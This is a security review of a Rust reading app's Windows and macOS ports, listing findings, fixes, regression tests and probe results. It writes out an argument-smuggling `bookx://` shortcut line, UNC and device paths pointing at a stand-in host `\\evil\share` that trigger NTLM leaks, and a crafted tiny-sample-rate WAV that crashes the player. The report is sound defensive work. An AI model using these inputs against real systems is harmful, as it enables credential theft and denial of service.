# Security review of the Windows and macOS ports (PR #125, `port-spike`)

Date: 2026-12-14. Reviewer: independent (read the code, did not rely on PR text). Scope: `git diff origin/main...origin/port-spike`
at `4902f1e`, focused review per `docs/security.md` (model, severity rubric S0-S4, section 8 checklist, section 10 records) and
`AGENTS.md` section 6. Method: source reading, `cargo deny check`, grep of `forbid(unsafe_code)`, small local probes (a stand-alone copy of
`single_instance.rs` and a unit probe of `bookx-audio`, both run on Linux; neither is committed). **Nothing was run on Windows or macOS**
(no VM, no Mac, no Wine); every Windows/macOS statement is from reading the code and the Rust standard library source, and is marked
*(reasoned)* where no test shows it.

**Status (2026-12-14):** F1, F2, F3, F6, F9 and the cheap parts of F4, F5 and F8 are fixed, with tests; F7 and F10-F13 and the
rest of F4/F8 are future work. The record, the tests and the residual risk are in `docs/security.md` section 10
(2026-12-14) and section 7 (P5). The text below is the review as delivered.

Severity: the repository rubric S0-S4 (docs/security.md section 6) with the audit label in brackets (critical/high/medium/low/info).

## Summary

**No critical or high finding.** Nothing here needs an emergency fixer.

| # | Finding | OS | Severity | Release |
|---|---|---|---|---|
| F1 | `bookx://` handler shares the file-open command line: argument injection (`--doc \\host\share\x.epub`) | Windows (macOS: not affected) | S1 [medium] | fix before tag (small) |
| F2 | Resampler output is unbounded for a file with a tiny sample rate: one 8192-frame chunk of a 1 Hz WAV allocates 3.1 GB (reproduced) | Windows, macOS (Linux with `native`) | S2 [medium] | fix before tag (small) |
| F3 | Windows linked-file rule accepts UNC, `\\?\UNC\`, `\\.\` device and `CON.epub`-style paths: outbound SMB/WebDAV (NTLM leak) from a hostile catalogue | Windows | S1/S2 [medium] | fix before tag (small) |
| F4 | `open_contained` has no post-open containment check on Windows and macOS (Linux has `/proc/self/fd`); the Windows open refuses OneDrive placeholders (availability) | Windows, macOS | S2 [low] | ship with note, fix next |
| F5 | Windows single instance: serial accept loop lets any local account block forwarding (reproduced), unauthenticated "ok" answer, secret-prefix hash instead of HMAC, docs claim inaccurate | Windows | S2/S3 [low] | ship with note, fix next |
| F6 | Calibre import `safe_rel` accepts Windows device names and `:` (alternate streams) in components | Windows | S2/S3 [low] | ship with note |
| F7 | macOS: `disable-library-validation` on every executable; the downloaded ONNX Runtime is hash-checked at download only (not at load) | macOS (Windows for the load part) | S3/S4 [low] | ship with doc, plan helper |
| F8 | Release CI: `actions/cache` restores `target` and the cargo registry (prefix `restore-keys`) inside the jobs that sign; MSYS2/Homebrew inputs are unpinned | CI | S4 [low] | ship with doc, fix next |
| F9 | espeak-ng search path on Windows includes `C:\msys64\ucrt64\bin` (parent folder is writable by Authenticated Users on a default install) and PATH before it | Windows | S3 [low] | ship (zip bundles its own first) |
| F10 | Diagnostics scrubber misses differently-cased Windows paths, UNC host names and a space-containing foreign user name | Windows | S4 [low/info] | future |
| F11 | Dev hooks (`BOOKX_DEV_SCRIPT`, `convertto=`, `win-dump`) are compiled into release builds on every OS | all | S4 [info] | future |
| F12 | No owner-only mode for secret-bearing files in a user-chosen folder on Windows (`.bookx-abs-secret`, CLI `serve` key/state) | Windows | S4 [info] | future |
| F13 | No explicit DLL search hardening (default search is app folder first, which is fine) | Windows | S4 [info] | future |

Recommendation at the end. Ruled-out items are in section "Ruled out".

---

## 1. Linked-file serving rule on Windows / macOS (`crates/bookx-serve/src/stream.rs`)

Code read: `open_plain` (unix `O_NOFOLLOW|O_NONBLOCK`; Windows `FILE_FLAG_OPEN_REPARSE_POINT` + attribute check; other: refuse),
`open_contained`, `open_registered`, `linked_name_ok`, callers `server.rs:328` and `:362` (the path comes from the catalogue, the request only
carries a numeric id: URL-encoded separators in the HTTP layer cannot reach it).

### What holds
* Extension list and dotfile rule are applied to the *name*, case-insensitively (`to_ascii_lowercase`), on all three systems; same code, same
  rule everywhere.
* `..`: `std::path` yields `ParentDir` for `..` on Windows with either separator **and also inside `\\?\` paths** (std
  `parse_single_component`: `b".." => ParentDir` regardless of prefix), so `..\`, `../` and mixed separators are refused.
* Final-component symlink/junction is refused on Windows by the handle's `FILE_ATTRIBUTE_REPARSE_POINT` (opened with
  `FILE_FLAG_OPEN_REPARSE_POINT`, so the attribute is the link's own). Directory, FIFO, device: `is_file()` false.
* macOS: `..namedfork/rsrc` and `..namedfork/data` end in `rsrc`/`data` (no allowed extension) -> refused; `x.epub/..namedfork/rsrc` too.
  APFS case-insensitivity is harmless: the checks are on the spelling given, the file served is the one the OS resolves, and it must still
  have an allowed extension. Firmlinks are plain path aliases.
* Alternate data streams: `file.epub::$DATA` has extension `epub::$DATA` -> refused. `secret.txt::$DATA` too.

### F3 [S1/S2, medium, Windows]: UNC, `\\?\UNC\`, `\\.\` and device names are "absolute" and are opened *(reasoned)*
`Path::is_absolute()` is true on Windows for any path with a prefix and a root: `\\attacker\share\x.epub`, `\\?\UNC\attacker\share\x.epub`,
`\\attacker@80\x\y.epub` (WebDAV), `\\.\pipe\x.epub`, `\\?\GLOBALROOT\Device\...\x.epub`. `open_registered` passes all of them to `open_plain`
(`open_registered`, stream.rs:313-326). `OpenOptions::open` on a UNC path makes the machine authenticate to that host (NTLMv2 hash leak,
or an SMB relay), before `is_file()` is even looked at. The catalogue is not trusted (adversary A6: restored backup, shared library,
imported Calibre `metadata.db` in `absolute` mode); any client allowed by the server's auth can trigger it with `GET /download/<id>`
(and `/cover/<id>` for `.jpg`). The same absolute catalogue path is opened by the app itself (reader, import, health check) via
`Library::book_path`, so the exposure is wider than the server; the server is simply where the rule is written down.
`CON.epub`, `NUL.epub`, `COM1.epub` resolve to devices in the Win32 namespace (not for `\\?\`): opening is refused later by `is_file()`, but
the open itself can block or have side effects (serial port, console).
Impact: a hostile catalogue can make the Windows user's machine contact an arbitrary host (NTLM hash disclosure, internal network probing).
The result of the file is never returned for non-regular files, so no content leak.
Fix (server, small): in `open_registered`, on `cfg!(windows)` refuse a path whose first component is a `Prefix` of kind `UNC`, `VerbatimUNC`,
`DeviceNS` or `Verbatim` (non-disk), and any file-name component for which `bookx_core::util::is_windows_device_name` is true (the helper exists
since this diff) and any file name containing `:`. Decide separately for the app: a linked Calibre library on a NAS is a legitimate UNC use, so
there refuse UNC unless the *library root the user chose* is itself that UNC share (compare the share prefix).
Regression test (Windows only, unit test next to `linked_name_ok`; Linux CI can test the pure part by moving the decision into a function
taking `&str`):
```rust
#[test]
fn unc_device_and_stream_paths_are_not_linked_files() {
    for p in [r"\\evil\share\a.epub", r"\\?\UNC\evil\share\a.epub", r"\\.\pipe\a.epub",
              r"C:\x\CON.epub", r"C:\x\a.epub:stream.epub", r"\\?\GLOBALROOT\Device\x\a.epub"] {
        assert!(!linked_path_ok(p, Registered::Book), "{p}");
    }
    assert!(linked_path_ok(r"C:\Users\me\Books\a.epub", Registered::Book));
}
```
8.3 short names (`SECRET~1.PDF` for `secret.pdfx`) can satisfy the extension rule for a file whose real extension merely *starts with* an allowed
3-letter one (`pdf`, `jpg`, `png`, `rtf`, `fb2`, ...). Practical value to an attacker is negligible (no sensitive files have such names) and 8.3
creation is often off; listed under F4's fix (compare `GetFinalPathNameByHandle`).

### F4 [S2, low, Windows + macOS]: no containment re-check after open outside Linux
`open_contained` on Linux ends with the `/proc/self/fd/N` containment check. macOS and Windows have only canonicalize -> `starts_with(root)` ->
open; Windows also lacks the dev/ino "does the path still name this file" check that Unix has. A directory component swapped for a
symlink/junction between `canonicalize` and `open` (TOCTOU) is followed (only the final component is protected), so a file outside the library
root with an allowed *or* any name can be served. Needs an attacker who can write inside the library folder concurrently (shared/synced
folder, hostile removable library), hence low. Same gap for 8.3 names.
Fix: after the open, `fcntl(F_GETPATH)` on macOS (`nix` is already a dependency with the `fs` feature) and on Windows compare
`same_file::Handle::from_file(file.try_clone()?)` with `Handle::from_path(&path)` (safe API, `same-file` is already in `Cargo.lock` through
`walkdir`) and re-`canonicalize` the path and re-check `starts_with(root)`.
Availability bug found on the way: refusing *every* reparse point also refuses OneDrive/Dropbox "files on demand" placeholders
(`IO_REPARSE_TAG_CLOUD_*`), which is where Windows puts `Documents` by default, so a library or linked Calibre folder there is not served.
Use `file.metadata()?.file_type().is_symlink()` (std reads the reparse tag from the handle: true only for symlink and mount point/junction)
instead of the raw attribute bit.

### Ruled out
Trailing dots/spaces (`a.epub.`, `a.epub `: the extension seen by Rust is `""`/`"epub "`, refused; and Win32 trimming cannot turn an
allowed name into a forbidden one, only the reverse), drive-relative `C:foo` and `\foo` (not absolute: go to `open_contained`, where
`root.join` + canonicalize + `starts_with` stop them), `..\` and mixed separators, `\\?\` bypass of `..` (see above), URL-encoded
separators (id only), macOS firm-links and resource forks (above), case games on extension and dotfile rule.

---

## 2. Windows single instance (`src/single_instance.rs`, `src/main.rs`)

Read in full. Facts: listener `TcpListener::bind((127.0.0.1, 0))` (loopback IPv4 only, not `0.0.0.0`, not `::`); secret = two
`generate_token()` values; file `instance.json` in `%LOCALAPPDATA%\adhadse\Bookx\data` (profile folder: ACL is user/SYSTEM/Administrators;
`BOOKX_INSTANCE_FILE` overrides); request = one JSON line `{nonce, body, mac}`, `mac = SHA256(secret \n nonce \n body)`, compared in constant time;
the server never sends anything but `ok`/`no`; failure of any kind -> normal start.

### Who can connect
Any local account and any local process can open the socket. A browser cannot do anything useful: an HTTP request's first line ends at
`\r\n`, is not an `Envelope`, and gets `no` (probe `http_from_a_browser_is_just_refused`, passes); DNS rebinding does not help because there is no
Host-based logic and the port is random. Without the secret nothing runs (probe `a request signed with another secret is refused` exists in the
repository). The file is not readable by other users on a default Windows profile.

### F5 [S2/S3, low, Windows]
1. **One slow connection blocks the listener.** The accept loop handles one connection at a time (`for stream in listener.incoming()` ->
   `read_request`); `set_read_timeout(2 s)` is per `read`, not per request, and `take(256 KiB)` bounds only bytes. Probe (copy of the module,
   Linux): an idle connection makes a legitimate `forward()` fail after 2.01 s; a client dripping one byte per second blocks it for as long as it
   likes (`slow_drip_blocks_legit_forwarding_indefinitely`, passes = DoS reproduced). Effect: the user's `bookx.exe book.epub` does not reach the
   running window; because fail-open starts a second process, which then **overwrites `instance.json` and listens itself**, the first instance is
   orphaned (a later start talks to the second). The library lock still keeps the second window read-only, so this is a nuisance (S2/S3), not a
   data risk. A browser cannot cause it (needs a raw socket); another local account can.
   Fix: a total deadline (`Instant` + shrinking `set_read_timeout`) and a thread per connection (or drop the connection after 2 s overall).
2. **The server is not authenticated to the client.** The `ok` answer is a constant. If `instance.json` is stale (the file is never removed) and
   another program owns the port, the client sends it the request in clear (file paths contain the user name; links) and, on `ok`, **exits
   without opening the file**. docs/security.md section 10 says a stale file's port "learns nothing": the body and MAC do go over the wire
   (the secret does not; the MAC does not allow brute force of a 256-bit secret). Fix: the server answers `ok <HMAC(secret, nonce)>`, the client
   verifies it; remove the file on clean exit.
3. **Replay**: a captured line is accepted again (probe `replay_is_accepted_twice`). Documented in 10 as requiring loopback sniffing, which needs
   Administrator on Windows (or npcap): accept, but the nonce can be remembered cheaply (last N nonces).
4. `SHA256(secret || ...)` is a secret-prefix construction (length extension). Not exploitable here because the extended body would not parse as
   `Wire` (trailing bytes after the JSON object are rejected by `serde_json::from_str`), but use `hmac` (already a dependency of `bookx-secrets`).
5. Race on the port/file: two simultaneous first starts both fail `forward`, both `serve`, last writer wins, the other listener is orphaned; the
   library lock arbitrates. Fine.

### Path handling of the forwarded file
After a valid MAC the paths go through `open-files` (import) / `open-doc` exactly like a double click; nothing is executed. They are the paths the
second process was started with. The path validity filter (`launch::parse`: `exists`) runs in the *second* process, so a UNC path in the
arguments is already contacted there (see F1). The first process does not re-validate; acceptable because the sender holds the secret.

### F1 [S1, medium, Windows]: `bookx://` shares the file-open command line
`integrate.rs:183` registers `"exe" "%1"` for file types **and** for `HKCU\Software\Classes\bookx`. The `bookx://` URL is attacker-controlled
text. Windows does not escape `"` in `%1` for URL protocols; Chromium and Firefox percent-encode it, but `ShellExecute` callers that do not
(Office hyperlinks, chat clients, `Start-Process`, and a `.url` shortcut delivered by mail or a zip: `URL=bookx://x" --doc "\\evil\share\a.epub`)
produce the command line `bookx.exe "bookx://x" --doc "\\evil\share\a.epub"`. `launch::parse_with` then takes `--doc <path>` and any plain
existing path as a request: import and open of an attacker-chosen file (hostile-book surface A1, and an SMB/NTLM connection for a UNC path via
`p.exists()`); `--safe-mode` and `--edit ...` are accepted as well. Precondition: the user ran `Register-FileTypes.cmd` (opt-in) and opens the
crafted link. On macOS the URL arrives as an Apple event and `path_of` drops any `://` that is not `file://`: not affected (note: this means
`bookx://` links do not work on macOS, functional only).
Fix: a `bookx://` invocation is link-only. In `launch::parse_with`, if any argument `is_link`, return a `Request` with that single link (first
one) and nothing else; register the protocol as `"exe" --link "%1"` where `--link` consumes exactly one argument and ignores the rest. Also drop
UNC/device paths in `path_of` for arguments that do not come from the shell's file association (`--doc`).
Regression test (pure, `src/launch.rs`):
```rust
#[test]
fn a_link_with_smuggled_arguments_is_only_a_link() {
    let r = parse_with(&a(&["bookx://x", "--doc", r"\\evil\share\a.epub", "--safe-mode"]), Path::new(CWD), &all);
    assert_eq!(r.links, ["bookx://x"]);
    assert!(r.files.is_empty() && r.docs.is_empty() && !r.safe_mode && !r.edit);
}
```

---

## 3. Dependencies

`git diff origin/main...origin/port-spike -- Cargo.lock`: added crates (versions): alsa 0.11.0, alsa-sys 0.4.0, block2 0.6.2, combine 4.6.10,
coreaudio-rs 0.14.2, **cpal 0.18.2**, dasp_sample 0.11.0, dispatch2 0.3.1, **fs4 1.1.1**, jni 0.22.4, jni-macros 0.22.4, jni-sys 0.3.1 and 0.4.1,
jni-sys-macros 0.4.1, mach2 0.6.0, ndk 0.9.0, ndk-context 0.1.1, ndk-sys 0.6.0, ntapi 0.4.3, num-derive 0.4.2, num_enum 0.7.6 (+derive),
objc2 0.6.5 and 10 `objc2-*` crates, same-file 1.0.6, simd_cesu8 1.2.1, **sysinfo 0.38.4**, thiserror 1.0.69 (+impl), walkdir 2.5.1, web-sys 0.3.107,
winapi 0.3.9 (+2 target stubs), winapi-util 0.1.11, windows 0.62.2 (+collections, future, numerics, threading, link 0.101.0, sys 0.101.0).
`keyring` 3.6.3 and `oo7` were already in the lock on main (keyring is now the only backend on Windows/macOS; oo7 is Linux/Unix only).

* `cargo deny check` (0.21.0, `all-features`, all targets): **advisories ok, bans ok (duplicate-version warnings only), licenses ok, sources ok**
  (all crates.io; no git/registry other than crates.io). One stale ignore warning (RUSTSEC-2026-0249 not encountered) is cosmetic.
* Build scripts that run code: `cpal` (`build.rs`), `alsa-sys` (pkg-config, only with `native` on Linux), `jni` (`build.rs`); proc macros:
  `jni-macros`, `num_enum_derive`, `num-derive`, `objc2` derive helpers. All are well-known upstream crates; none touches the network.
  android crates (`jni`, `ndk*`) appear only because cpal lists them for the Android target; they are not compiled on desktop.
* `unsafe`: cpal (~200 uses), sysinfo, fs4 (9), windows/objc2 bindings are FFI wrappers by nature; they handle data from the OS, not from files.
  **`#![forbid(unsafe_code)]` is intact: 20 of 20 library crates before and after** (`git grep forbid(unsafe_code)` on both refs). New `unsafe` in
  the tree: one line in `src/ui/gtk_env.rs` (`glib::setenv`, bookx GUI crate, called first thing in `main`, has a `// SAFETY:`); docs/security.md
  still says 9 `unsafe` uses in `bookx`: now 10, update the count.
* `fs4` and `sysinfo` are used through safe APIs from forbid-crates (`bookx-serve::devfs`, `bookx-store::guard`); `sysinfo` features are reduced
  to `system`/`disk`; it only reports memory, CPU of this process, disks (types, not names) and a pid probe.
* Pin/policy: `cpal` pulls `windows 0.62`/`windows-sys 0.101`, two more `windows-sys` generations (0.60, 0.61) and thiserror 1: more code,
  not more risk; a `deny.toml` `skip` list is optional.

---

## 4. Secrets path, logs and dev hooks

* **Backends** (`bookx-secrets/src/lib.rs:170-260`): macOS Keychain and Windows Credential Manager via `keyring` 3.6.3 (`apple-native`,
  `windows-native`), probed with a write/read/delete of an item at start. A failure returns `Unavailable` -> encrypted `secrets.vault` (Argon2id
  + ChaCha20-Poly1305) -> memory only. **No plaintext file path exists**; `BOOKX_SECRETS=memory|none` only select the in-memory/none stores and
  are test switches (same-user environment). The repository scenarios `s_secrets_no_keyring[_not_in_file]` cover the visible note and the no-file
  guarantee. OK.
  Note *(not verified on Windows)*: `keyring` stores Windows items with `CRED_PERSIST_ENTERPRISE` (it may roam with a domain profile); same user,
  not a boundary, but document it for managed PCs.
* **Logs/diagnostics**: new Windows/macOS fields are classes (RAM class, free-space class, file-system class, "Memory of Bookx" class); disk
  names/mount points from `sysinfo` are used only to classify. `os_name()` returns `windows`/`macos` (no build number, no host name). Scrubbers
  now cover `USERNAME`, `\`-separated home and `C:\Users\<name>`. Gaps: see F10. New log lines of the single instance contain counts and the
  loopback port only.
* **Dev hooks**: `BOOKX_DEV_SCRIPT` and friends are read from the process environment in every build (`src/devtools.rs:50`), including the
  new `app:win-dump`, `library:convertto=<target>:<path>` (writes a file anywhere the user can) and screenshots. They cannot be triggered
  remotely or by another user: not through the single-instance socket (which carries only links, files, docs), not through `bookx://`, not
  through file associations (only argv). A process that can set the environment of Bookx already runs as the user. F11 (info): gate them behind
  a debug build or `BOOKX_DEV=1`, and never copy `BOOKX_*` into the child processes (`app.rs:2085` already removes the script for a child).

---

## 5. Bundles, packaging, release CI

### Windows
* **DLL search**: `bookx.exe` and every DLL sit in `Bookx/bin`; with the default search order the application folder is searched first, then the
  system folders, and the current directory only after them, so unpacking into `Downloads` is safe unless a DLL the app needs is missing from
  `bin` *and* from System32 (phantom DLL). `windows-bundle.sh` copies the DLL closure with `ldd` and the VC++ runtime app-local. The ONNX DLL is
  loaded by absolute path from the user's data folder, its dependencies come from `bin`. Rust's `Command::new` does not search the current
  directory. No `SetDllDirectory`/`SetDefaultDllDirectories` call exists (F13, info: a manifest/linker option `DEPENDENTLOADFLAG` is a cheap
  extra for the MSVC toolchain; the MSYS2 GNU build has no equivalent flag, so keep the closure complete and test on a clean VM).
* **`Register-FileTypes.cmd`**: paths are always inside double quotes (`"%~dp0bin\bookx-cli.exe"`), `%~dp0` is not re-expanded (no delayed
  expansion), `&`, `^` and spaces in a folder name are inert; the generated `.reg` text escapes `\` and `"`, `check_exe` refuses quotes and
  control characters; it writes only `HKEY_CURRENT_USER\Software\Classes`, `Software\Bookx`, `Software\RegisteredApplications` (no HKLM); the temp
  file is `%TEMP%\bookx-filetypes.reg` (per-user folder). The one defect is the `%1` of `bookx://` (F1).
* Windows zip unsigned unless a certificate exists (SmartScreen); Mark-of-the-Web is not stripped. Fine.

### macOS (F7, [S3/S4, low])
* Hardened runtime and `com.apple.security.cs.disable-library-validation` are applied to **every** executable (espeak-ng, bookx-cli, bookx-bin,
  the launcher script, the bundle) through `EXEC_OPTS`. The entitlement is only needed by the process that `dlopen`s the downloaded ONNX Runtime
  (`bookx-bin`). With library validation off, any dylib that the process loads from a path an attacker can influence is accepted (GTK/pixbuf
  modules through `GTK_MODULES`/`GIO_EXTRA_MODULES`/`GDK_PIXBUF_MODULE_FILE` in a polluted environment, a replaced dylib in a user-writable
  install under `~/Applications`). `DYLD_*` is still ignored (no `allow-dyld-environment-variables`). Impact is "same-user code execution becomes
  a persistent, notarised-process-resident one", i.e. S3/S4.
  Alternatives, best first: (1) run the ONNX inference in a helper executable (`bookx-tts-helper`) signed with the entitlement while `bookx-bin`
  keeps library validation (the app parses hostile books; the helper parses only model files); (2) keep one entitlement but drop it from
  `espeak-ng` and `bookx-cli` (change `EXEC_OPTS` per binary: one line); (3) ship the ONNX Runtime inside the app, signed with our team ID (the
  hash would change; this loses the "same file as Microsoft's" pin but makes the entitlement unnecessary).
* `Info.plist` registers the `bookx` scheme; GTK's `open` signal gives `file://` URIs only; links are ignored (not a vulnerability).
* Launcher: `PATH="$here:$PATH"` puts the app folder first (good; no relative entries), `exec` with `"$@"`.
* **Downloaded ONNX Runtime and voices** (`crates/bookx-tts`): pinned URLs over TLS and pinned SHA-256 of the *extracted* library for every
  origin (NuGet by Range requests of one member, GitHub tarball), sizes pinned, `runtime_pack_for` tests assert a 64-hex hash for every
  origin and file. Windows/macOS arm64 have NuGet only; macOS x86_64 uses the 1.23.0 GitHub build (older than the 1.31.1 elsewhere; recheck
  advisories before each release). **Integrity is checked at download, not at load**: `is_installed` trusts the marker and the size; the
  library sits in the user's data folder (not a privilege boundary: the same user can already run code) and `ORT_DYLIB_PATH` can override it.
  Hardening: hash the file (17-45 MB, ~50 ms) right before `ort::init_from`, and ignore `ORT_DYLIB_PATH` outside debug builds.

### Release CI (`release.yml`, `package-desktop.yml`, `ports.yml`)
Good: all actions pinned by SHA; workflow permissions `contents: read` by default; `id-token`/`attestations`/`contents: write` only in `publish`;
`desktop` jobs get `contents: read` and no `id-token`; signing steps are guarded by `inputs.sign` (a tag push, never a dry run) and the secrets are
step-scoped `env`, never printed, certificate files deleted in `finally`/keychain deleted in an `always()` step; the PR workflow `ports.yml` has
`sign: false` and uses `pull_request` (not `_target`); no `${{ github.event.* }}` or `inputs.*` text is interpolated into `run:` (checked with a
script over every workflow: only a numeric matrix value); `linux_only` is a `workflow_dispatch` input (needs write access) that skips the desktop
jobs and makes the release say so; `publish` still re-verifies `SHA256SUMS` after the artifact transfer and cosign-verifies each file.
* **F8 [S4, low]** `actions/cache` restores `target` (and the cargo registry on macOS) in the same jobs that sign, with a `restore-keys` prefix
  (`ports-windows-`, `ports-macos-arm64-`). A cache entry written by a branch/PR run on the default branch scope can be restored by a tag run; a
  poisoned `target/release` (cargo trusts fingerprints) would be bundled and then signed with the Developer ID/Authenticode key and attested.
  Fix: `if: ${{ !inputs.sign }}` on the cache steps (or a cache key containing the commit), so signed builds are always clean builds.
  Also: MSYS2 `update: true` and `brew install` (unpinned) decide the bundled DLLs/dylibs, `cargo install --locked cargo-deb cargo-generate-rpm`
  has no version pin: provenance covers the build, not those inputs; document it in `docs/releasing.md` and pin versions of the cargo tools.
* Tag naming: `ref: ${{ github.ref_name }}` goes to `wiki-deploy.yml` as an input, which reads it through `env: INPUT_REF` (checked), not in a
  `run:` line: no script injection through a tag name.

---

## 6. Audio (`bookx-audio` native sink, `resample.rs`, `buffer.rs`, `output.rs`)

* Parsers (`id3`, `mp4`, `ogg`, `vorbis`, `scan`, `limits.rs`) are **unchanged** by the port; the hard limits (24 MiB ID3, 48 MiB moov, 16 MiB
  cover, 5000 chapters, depth 12, 512 Ogg pages, zip entries/total) still apply; `forbid(unsafe_code)` is intact. Decoding stays in Symphonia.
* `Ring` (`buffer.rs`): capacity from device rate and channels (device values, not file values), `free = capacity.saturating_sub(len)`; `push`
  cannot overflow it; callbacks use `try_lock` and write silence; volume clamped; stall timeout. Channel count of a file is `u8` (<= 32 in
  Symphonia), the device side `u16`. No finding.

### F2 [S2, medium, Windows + macOS; Linux with feature `native`]: tiny sample rate => multi-gigabyte allocation (reproduced)
`Converter::new(src_rate, ...)` has `step = src_rate / dst_rate`; `process` emits `frames / step` frames per call into an unbounded `Vec<f32>`.
`Output::write` feeds it chunks of `CHUNK_FRAMES = 8192` source frames (`output.rs:30`). A WAV whose header says 1 Hz is accepted by the
decoder (`Decoder::open` returns rate 1; probe `a_one_hertz_wav_decodes_with_rate_one` passes) and then, at a 48 kHz stereo device,
```
Converter::new(1, 1, 48_000, 2).process(&[0i16; 8192]) -> 786 432 008 samples = 3 145 MB   (probe, debug build, 25 s)
```
for **one chunk**; 100 Hz still gives 126 MB per chunk and `scratch` keeps its capacity. A hostile audiobook (A1: downloaded `.wav`/`.flac`/
`.ogg` with a 1-10 Hz header, a few KB) makes the process abort on allocation failure or swap the machine to death the moment it is played
(or when the auto-advance reaches it). Rates above the device rate are safe (step > 1, output smaller than input).
Fix (either): clamp the source rate at the decoder to a sane range (`8_000..=768_000`, refuse the file otherwise: `Decoder::open` and
`stream_info`), and cap the converter output per call (`out.len()` bound, then process the chunk in smaller pieces: split the input so that
`estimate(frames) <= 1<<20`). Regression test (add to `crates/bookx-audio/tests/`):
```rust
#[test]
fn a_file_with_a_tiny_sample_rate_cannot_make_the_converter_allocate_gigabytes() {
    let mut c = bookx_audio::resample::Converter::new(1, 1, 48_000, 2);
    let mut out = Vec::new();
    c.process(&vec![0i16; 8192], &mut out);
    assert!(out.len() < 4_000_000, "{} samples", out.len());
}
```
(it fails today: 786 432 008.)

---

## 7. Other diff items

* **Command parsing** (`bookx-audio/src/command.rs`): the Windows rule makes `\` an ordinary character *outside quotes* only; quotes still
  group, nothing is expanded, the program must be absolute and without `..`, `{rate}` is substituted per word after splitting, so no new argument
  injection exists: the variable is user-controlled (S3). A UNC player path is accepted by `is_absolute` (user's own choice). The tts copy was
  deleted and is now this one.
* **Library lock** (`bookx-store/guard.rs`): pid + start time liveness through `sysinfo`; undecidable counts as alive (fail safe); a hostile
  lock file can only keep the library busy (DoS of one's own library, already possible).
* **F6 [S2/S3, low, Windows]** `calibre.rs::safe_rel` rejects `..`, `\`, drive and leading `/`, but not Windows device names or `:` inside a
  component. `Author/CON` or a `name` of `x:y` becomes `<lib>\Author\CON\<name>.epub` / an alternate-stream path; `CON.epub`, `NUL.epub` and
  `COM1.epub` are devices (a read can block the import thread). They cannot leave the library folder (the join is by component), so this is
  availability. Fix: reject components for which `is_windows_device_name` is true or that contain `:`/`*`/`?`/`<`/`>`/`|`/`"`; test
  `assert!(!safe_rel("A/CON")) && !safe_rel("A/b:c")` (fails today).
* **F9 [S3, low, Windows]** `phonemize.rs::espeak_search_dirs`: program lookup is exe folder, then **PATH** (pre-existing, but AGENTS.md section 6 says
  no PATH lookup for a program that matters), then `C:\Program Files\eSpeak NG` (admin-only, fine), `C:\Program Files (x86)\eSpeak NG` and
  `C:\msys64\ucrt64\bin`. A folder created directly under `C:\` inherits "Authenticated Users: modify", so on a shared PC another account can plant
  `espeak-ng.exe` there and get code execution as whoever uses read aloud with the *unbundled* build. The zip ships `bin\espeak-ng.exe`, found
  first, so the release is not affected. Fix: drop the `msys64` entry from release builds (keep it behind a debug/dev flag) and prefer the exe
  folder only for the bundled layout.
* **F10 [S4]** `diagnostics::redact`/`debug_log::scrub` replace `C:\Users\<name>` case-sensitively and stop at a space: a lowercased path
  (`c:\users\anna\...`), a foreign profile `Anna Smith` (keeps ` Smith\...`) or a UNC `\\server\share` host name stay in a shared report. Add
  `(?i)`, allow spaces up to the next separator for `\Users\` and a UNC rule `\\\\[^\\\s]+\\[^\\\s]+` -> `<network-share>`; test with the three
  strings.
* **F12 [S4]** `write_private` in `cert.rs`, `abs/ids.rs` and the kosync store have no Windows branch (no ACL). The app's defaults live in the
  profile folder; `.bookx-abs-secret` is created in the *library root*, which can be `D:\Books` with inherited "Authenticated Users" read. The
  secret only derives opaque ids (not a credential), but say so in the code comment, and keep real secrets out of the library folder.
* **Unverified claims in docs**: `docs/security.md` section 10 (single instance) says the stale-port case "learns nothing"; correct it (F5.2).
  Section 4.1 still says the Keychain/Credential Manager are reached through `oo7`; they are reached through `keyring` now.

---

## Residual risks (not findings)
1. Windows and macOS code paths were reviewed, not executed; the Windows reparse-point and UNC behaviour above is from the std source and
   Win32 semantics. A tester with a Windows VM should run the regression tests proposed here on `x86_64-pc-windows-gnu` (compiles; cannot run
   here).
2. Everything bundled from MSYS2/Homebrew is whatever was current at build time; the signature attests *who built it*, not the inputs.
3. Same-user code execution (malware, another app) can plant a dylib/DLL for the downloaded ONNX Runtime, read `instance.json`, and use the dev
   hooks: outside the model, mitigated only by F7's helper design.
4. The unsigned Windows build and ad hoc macOS build rely on users following the Gatekeeper/SmartScreen instructions.
5. Intel macOS ONNX Runtime is 1.23.0 (older).

## Release recommendation

* **Blocks the release (must fix before tagging):** nothing at S0. Three small, default-configuration S1/S2 fixes are recommended **before the
  tag** because the fixes are a few lines each and the exposure is on the new platforms only: **F1** (link-only `bookx://` invocation + test),
  **F2** (sample-rate clamp / output cap + test), **F3** (refuse UNC/device/stream paths in `open_registered`, device names in
  `safe_rel` + tests). If time is short, F1 and F3 can ship if the wiki's Windows page says "do not click `bookx://` links from untrusted
  sources" and "do not run a Bookx server on a restored backup you do not trust", but F2 should not ship: a 4 KB file crashes the player.
* **Can ship with documentation:** F4, F5, F6, F7 (state the library-validation exception in `docs/security.md`), F8 (document; make the cache
  step unsigned-only), F9.
* **Future work:** F10-F13, helper process for ONNX on macOS, load-time hash of the runtime, HMAC + server proof + nonce memory for the single
  instance, fuzz targets for the converter (rate/channel extremes) and `launch::parse`.

## Appendix: probes run (not committed)
* `si-probe` (copy of `single_instance.rs`): `slow_drip_blocks_legit_forwarding_indefinitely`, `idle_connection_holds_for_two_seconds_only`,
  `http_from_a_browser_is_just_refused`, `replay_is_accepted_twice` (4 passed; the first two document the DoS).
* `crates/bookx-audio/tests/sec_review_rate.rs` (local only): rate-1 WAV decodes with rate 1; converter output for one chunk is 786 432 008 samples.
* `cargo deny check`: advisories ok, bans ok, licenses ok, sources ok.
